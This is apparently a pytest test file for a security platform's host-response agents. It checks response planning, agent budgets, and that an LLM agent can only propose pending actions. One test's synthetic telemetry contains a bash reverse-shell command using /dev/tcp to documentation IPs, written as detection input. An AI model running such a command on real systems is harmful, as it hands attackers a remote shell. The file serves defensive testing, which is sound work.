"""AIR-sec stage 4: host agents (host_investigate, host_respond, incident_report) and the incident chain.

The whole chain runs with AI_PROVIDER=none (template report). A scripted model provider checks the LLM path:
the agent reads through the host tools and can only file pending proposals through the broker.
"""
from __future__ import annotations

import os
import sys
from datetime import UTC, datetime
from types import SimpleNamespace

import pytest
from app.actions.executors import host as host_actions
from app.agents import SPECS, AgentRuntime
from app.agents.providers import ModelTurn, Provider, ToolCall, Usage
from app.agents.specialists.host import plan_response
from app.models import AgentRun, loads
from app.models.actions import ActionRequest, ActionRun
from app.sentinel import config as config_module
from app.sentinel import incident
from app.sentinel.engine import Sentinel
from app.sentinel.store import MemoryStore
from sqlalchemy import select
from tests.conftest import wait_for
from tests.test_airsec_sentinel import HOST, TENANT, Clock, _wire, ev, proc, s3_sqli, s4_webshell

sys.path.insert(0, os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), 'sensor'))
from argus_sensor import arsenal  # noqa: E402

KEY = 'test-hostsensor-hmac-key-0123456789'
SHELL_SOURCE = '<?php echo "demo"; ?>'


# ---------------------------------------------------------------- deterministic response plan


def det(rule, **evidence):
    return {'id': f'd-{rule}', 'rule_id': rule, 'title': rule, 'evidence': {'host': HOST, **evidence}}


def test_plan_skips_what_autonomous_playbooks_already_did_and_proposes_follow_ups():
    detections = [det('sentinel.webshell', path='/var/www/html/u/shell.php'), det('sentinel.web_exec_process', pid=4242, exe='/usr/bin/dash'),
                  det('sentinel.reverse_shell', pid=5102, dst_ip='203.0.113.9'),
                  det('sentinel.persistence_cron', path='/var/spool/cron/crontabs/www-data', added_line='* * * * * x'),
                  det('sentinel.bruteforce_success', ip='10.0.0.1', user='root')]
    done = [{'action_type': 'host.file.quarantine', 'params': {'host': HOST, 'path': '/var/www/html/u/shell.php'}, 'status': 'executed'},
            {'action_type': 'host.process.suspend', 'params': {'host': HOST, 'pid': 4242}, 'status': 'executed'}]
    proposals, already, skipped = plan_response(HOST, detections, done, admin_ips={'10.0.0.1'})
    kinds = [(p['action_type'], p['params'].get('pid') or p['params'].get('ip') or p['params'].get('path')) for p in proposals]
    assert ('host.file.quarantine', '/var/www/html/u/shell.php') not in kinds and ('host.process.suspend', 4242) not in kinds
    assert ('host.process.kill', 4242) in kinds  # frozen with evidence: ending it is a human decision
    assert ('host.process.suspend', 5102) in kinds and ('host.firewall.block_ip', '203.0.113.9') in kinds
    assert ('host.cron.disable_entry', '/var/spool/cron/crontabs/www-data') in kinds
    assert ('host.process.kill', 5102) not in kinds  # not frozen yet
    assert not any(p['params'].get('ip') == '10.0.0.1' for p in proposals) and not any(p['action_type'] == 'host.user.lock' for p in proposals)
    assert 'administrator address' in {s['why'] for s in skipped} and len(already) == 2
    assert all(p['params']['host'] == HOST for p in proposals)


def test_agent_budget_caps_agent_runs_per_hour():
    clock = Clock()
    sentinel = Sentinel(config_module.load(), MemoryStore(clock=clock), clock=clock)
    wakes = []
    for n in range(8):  # eight distinct reverse-shell incidents, each a level-3 process (needs three agents)
        pid, host, ip = 6000 + n, f'h{n}', f'198.51.100.{n + 1}'
        entity = f'{host}:{pid}:/usr/bin/bash'
        cmd = f'bash -c bash -i >& /dev/tcp/{ip}/4444 0>&1'
        at = datetime.fromtimestamp(clock.now, UTC)
        stream = [proc(at, pid, cmd, name='bash', exe='/usr/bin/bash'),
                  ev('net.connect.outbound', at, actor='www-data', entity=ip, dst_ip=ip, dst_port=4444, pid=pid, exe='/usr/bin/bash',
                     process_name='bash', user='www-data', is_shell=True)]
        for event in stream:
            event = {**event, 'metadata': {**event['metadata'], 'host': host}, 'entity': entity if event['action'] == 'process.exec' else ip}
            wakes += [(w.level, w.reason, len(w.agents)) for w in sentinel.process(TENANT, event).wakeups]
        clock.now += 1
    spent = sum(n for _, reason, n in wakes if reason != 'budget_exhausted')
    demanded = sum(3 if lvl == 3 else (1 if lvl == 2 else 0) for lvl, _, _ in wakes)  # agent-run slots each wake wanted
    assert spent <= sentinel.config.agent_runs_per_hour  # ТЗ: at most 20 agent runs per hour
    assert demanded > 20 and any(reason == 'budget_exhausted' for _, reason, _ in wakes)  # the cap actually bit


# ---------------------------------------------------------------- the chain end to end, no LLM


@pytest.fixture
def lab(tmp_path, monkeypatch):
    """A fake host behind the arsenal, wired straight into the broker (no executor round trip)."""
    monkeypatch.setenv('ACTIONS_HOSTSENSOR_HMAC_KEY', KEY)
    root = tmp_path / 'host'
    (root / 'proc').mkdir(parents=True)
    calls: list[list[str]] = []

    def runner(argv):
        calls.append(list(argv))
        return (0, 'nftables v1.0.6', '') if argv[:2] == ['nft', '--version'] else (0, '', '')

    env = arsenal.HostEnv(root=str(root), proc_root=str(root / 'proc'), runner=runner, killer=lambda pid, sig: None)

    async def transport(ctx, h, action, mode, params):
        if mode == 'rollback':
            return arsenal.dispatch(env, action, mode, {}, params, 'lab')
        return arsenal.dispatch(env, action, mode, params, None, 'lab')

    host_actions.set_transport(transport)
    yield SimpleNamespace(env=env, root=root, calls=calls)
    host_actions.set_transport(None)


def _arm(app, client, headers):
    # SQLite is a single-writer store, so running the in-process queue with more than one worker lets
    # the concurrent incident chain and autonomous-response jobs deadlock on it ("database is locked").
    # The demo stand and production use PostgreSQL, which handles the concurrency; here we serialize the
    # workers so the demo-chain tests are deterministic.
    if app.state.settings.database_url.startswith('sqlite'):
        from functools import partial
        client.portal.call(app.state.queue.stop)
        client.portal.call(partial(app.state.queue.start, concurrency=1))
    app.state.settings.autoresponse_enabled = True
    app.state.settings.sentinel_respond_settle_seconds = 1.0
    assert client.post('/api/v1/actions/kill-switch', json={'enabled': False, 'reason': 'tests'}, headers=headers).status_code == 200
    assert client.post('/api/v1/hostsensor/playbooks/install', json={'mode': 'enforce'}, headers=headers).status_code == 200


def _runs(db, spec=None):
    db.expire_all()
    stmt = select(AgentRun).order_by(AgentRun.created_at)
    if spec:
        stmt = stmt.where(AgentRun.spec == spec)
    return db.execute(stmt).scalars().all()


def _woken(client, headers):
    r = client.get('/api/v1/sentinel/wakeups', headers=headers)
    if r.status_code != 200:  # SQLite can briefly lock under the concurrent chain + autonomous writes (prod is Postgres)
        return []
    return [w for w in r.json().get('items', []) if w.get('runs')]


def test_level_3_web_shell_runs_the_whole_chain_without_llm(app, owner, ingest_key, lab, db):
    client, headers = owner
    _arm(app, client, headers)
    shell = lab.root / 'var/www/html/hackable/uploads/shell.php'
    shell.parent.mkdir(parents=True)
    shell.write_text(SHELL_SOURCE, encoding='utf-8')
    r = client.post('/api/v1/ingest/hostsensor', json=_wire(s4_webshell(datetime.now(UTC))), headers={'X-API-Key': ingest_key})
    assert r.status_code == 200, r.text
    wait_for(lambda: _woken(client, headers), timeout=60)
    wake = _woken(client, headers)[0]
    assert wake['level'] == 3 and wake['status'] == 'completed', wake
    assert [run['spec'] for run in wake['runs']] == ['host_investigate', 'host_respond', 'incident_report']
    runs = {r.spec: r for r in _runs(db)}
    assert all(runs[s].status == 'completed' and runs[s].provider == 'none' for s in ('host_investigate', 'host_respond', 'incident_report'))
    assert runs['host_respond'].parent_run_id == runs['host_investigate'].id == runs['incident_report'].parent_run_id

    inv = loads(runs['host_investigate'].output_json)
    assert inv['verdict'] == 'confirmed_attack' and inv['host'] == HOST and inv['chain'] >= 2  # scenario 4 reaches level 3 by risk
    assert {'T1505.003', 'T1059.004'} <= {t['id'] for t in inv['techniques']}

    # autonomous playbooks contained the shell before the agents answered; the agent only proposed what is left
    executed = {r.action_type for r in db.execute(select(ActionRequest).where(ActionRequest.status == 'executed')).scalars().all()}
    assert {'host.file.quarantine', 'host.process.suspend'} <= executed
    assert not shell.exists()
    proposed = db.execute(select(ActionRequest).where(ActionRequest.agent_run_id == runs['host_respond'].id)).scalars().all()
    assert proposed and all(p.status == 'pending' for p in proposed)
    assert not db.execute(select(ActionRun).where(ActionRun.request_id.in_([p.id for p in proposed]))).scalars().all()  # nothing executed
    assert 'host.file.quarantine' not in {p.action_type for p in proposed}

    report = loads(runs['incident_report'].output_json)
    assert report['severity'] == 'critical' and HOST in report['title']
    assert 'T1505.003' in report['markdown'] and 'карантин файла' in report['markdown'] and 'шаблон без LLM' in report['markdown']
    assert report['pending_approvals']


def test_level_2_wakes_only_the_investigator(app, owner, ingest_key, lab, db):
    client, headers = owner
    _arm(app, client, headers)
    client.post('/api/v1/ingest/hostsensor', json=_wire(s3_sqli(datetime.now(UTC))), headers={'X-API-Key': ingest_key})
    wait_for(lambda: _woken(client, headers), timeout=30)
    wake = _woken(client, headers)[0]
    assert wake['level'] == 2 and [r['spec'] for r in wake['runs']] == ['host_investigate']
    assert [r.spec for r in _runs(db)] == ['host_investigate']
    inv = loads(_runs(db, 'host_investigate')[0].output_json)
    assert 'T1190' in {t['id'] for t in inv['techniques']} and inv['attacker_ips']


# ---------------------------------------------------------------- the LLM path: tools, proposals only


class ScriptedProvider(Provider):
    name = 'scripted'
    model = 'scripted-1'

    def __init__(self, turns):
        self.turns = list(turns)
        self.tools_offered: list[str] = []

    async def complete(self, system, messages, tools, max_tokens=16000):
        self.tools_offered = [t['name'] for t in tools]
        if not self.turns:
            return ModelTurn(text='', tool_calls=[], stop_reason='end_turn', usage=Usage(10, 5), model=self.model)
        return self.turns.pop(0)


def turn(*calls):
    return ModelTurn(text='', tool_calls=[ToolCall(id=f'c{i}', name=n, args=a) for i, (n, a) in enumerate(calls)], stop_reason='tool_use',
                     usage=Usage(100, 20), model='scripted-1')


async def test_llm_respond_agent_can_only_propose(app, client, lab, db):
    provider = ScriptedProvider([
        turn(('host_snapshot', {'host': HOST}), ('entity_risk', {'kind': 'host', 'entity': HOST})),
        turn(('propose_action', {'action_type': 'host.firewall.block_ip', 'params': {'host': HOST, 'ip': '203.0.113.77', 'minutes': 60},
                                 'reason': 'attacker address from detection d-1'})),
        turn(('propose_action', {'action_type': 'host.process.kill', 'params': {'host': HOST, 'pid': 1}, 'reason': 'evidence says kill init'})),
        turn(('submit_result', {'summary': 'proposed a block', 'proposals': [], 'already_done': [], 'not_proposed': [],
                                'escalate_to_human': True, 'prompt_injection_suspected': False})),
    ])
    from app.actions import broker
    from app.core.rbac import Principal, Role
    with app.state.db_factory() as ks:
        broker.set_kill_switch(ks, Principal(tenant_id=app.state.default_tenant_id, role=Role.owner, auth='system'), False, 'test',
                               settings=app.state.settings)
        ks.commit()
    runtime = AgentRuntime(app.state.settings, provider=provider, app=app)
    result = await runtime.run(SPECS['host_respond'], 'contain host', {'host': HOST, 'level': 3},
                               incident.incident_principal(app.state.default_tenant_id), app.state.db_factory)
    assert result.status == 'completed', result.error
    assert {'host_snapshot', 'entity_risk', 'propose_action', 'submit_result'} <= set(provider.tools_offered)
    db.expire_all()
    reqs = db.execute(select(ActionRequest).where(ActionRequest.agent_run_id == result.run_id)).scalars().all()
    assert [(r.action_type, r.status) for r in reqs] == [('host.firewall.block_ip', 'pending')]  # PID 1 was refused by the schema
    assert not db.execute(select(ActionRun)).scalars().all()
    assert all(c[:3] != ['nft', 'add', 'element'] for c in lab.calls)  # only dry runs reached the host
